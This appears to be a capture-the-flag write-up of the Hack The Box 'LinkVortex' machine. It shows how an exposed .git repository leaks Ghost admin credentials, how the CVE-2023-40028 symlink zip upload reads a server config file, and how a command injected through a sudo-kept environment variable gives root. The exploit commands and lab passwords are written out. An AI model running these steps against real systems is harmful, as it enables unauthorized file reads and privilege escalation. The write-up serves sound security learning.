---
layout: post
title:  "LinkVortex"
date:   2026-12-30 09:05:26 -0500
categories: HTB-machine linux easy
tags: HTB CTF writeup nmap ghost-cms git-dump cve-2023-40028 symlink sudo
---

{% raw %}
## Recon

I started with nmap. Only two ports are open:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1
80/tcp open  http    Apache (Ghost 5.58)
```

The website on port 80 is running Ghost 5.58. There are two vhosts, `linkvortex.htb` and `dev.linkvortex.htb`.

## Foothold

The `dev` subdomain has its `.git` folder exposed, so we can download the whole repository with `git-dumper`.

```bash
git-dumper http://dev.linkvortex.htb/.git/ ./ghost-source
```

This gives us the Ghost 5.58 source code. There are changes that were staged but never committed, so I checked the diff.

```bash
git diff --cached
```

In the diff, a password was changed to `OctopiFociPilfer45`. It works on the Ghost admin login with this account:

```text
admin@linkvortex.htb : OctopiFociPilfer45
```

## User

Ghost 5.58 is vulnerable to CVE-2023-40028. A logged in user can upload a zip file that contains a symlink, and Ghost will follow that link. This means we can read files on the server.

The interesting file here is `config.production.json`, so I made a symlink pointing to it and zipped it. The `--symlinks` option keeps the link as a link, instead of adding the file it points to.

```bash
ln -s /var/lib/ghost/config.production.json symlink.png
zip --symlinks theme.zip symlink.png
```

I uploaded the zip through `/ghost/api/v3/admin/db` and then read the config. It has the SMTP credentials for `bob`:

```text
bob : fibber-talented-worth
```

The same password works for SSH.

```bash
ssh bob@linkvortex.htb
```

Now we can get the user flag.

```bash
cat user.txt
```

## Root

First I checked what `bob` can run with sudo (`sudo -l`). There are two important things:

- `bob` can run `/usr/bin/bash /opt/ghost/clean_symlink.sh *.png` as root with no password.
- `env_keep+=CHECK_CONTENT` is set, so this environment variable is passed through to the script.

Inside the script there is a line like this:

```bash
if $CHECK_CONTENT; then
```

The script runs the value of `CHECK_CONTENT` as a command. Since we control the variable and the script runs as root, whatever we put in it also runs as root. I used it to read the root flag.

```bash
CHECK_CONTENT="/usr/bin/cat /root/root.txt" sudo /usr/bin/bash /opt/ghost/clean_symlink.sh /tmp/safe.png
```

And we are done. After that, I removed the symlinks and the quarantined files to clean up.
{% endraw %}
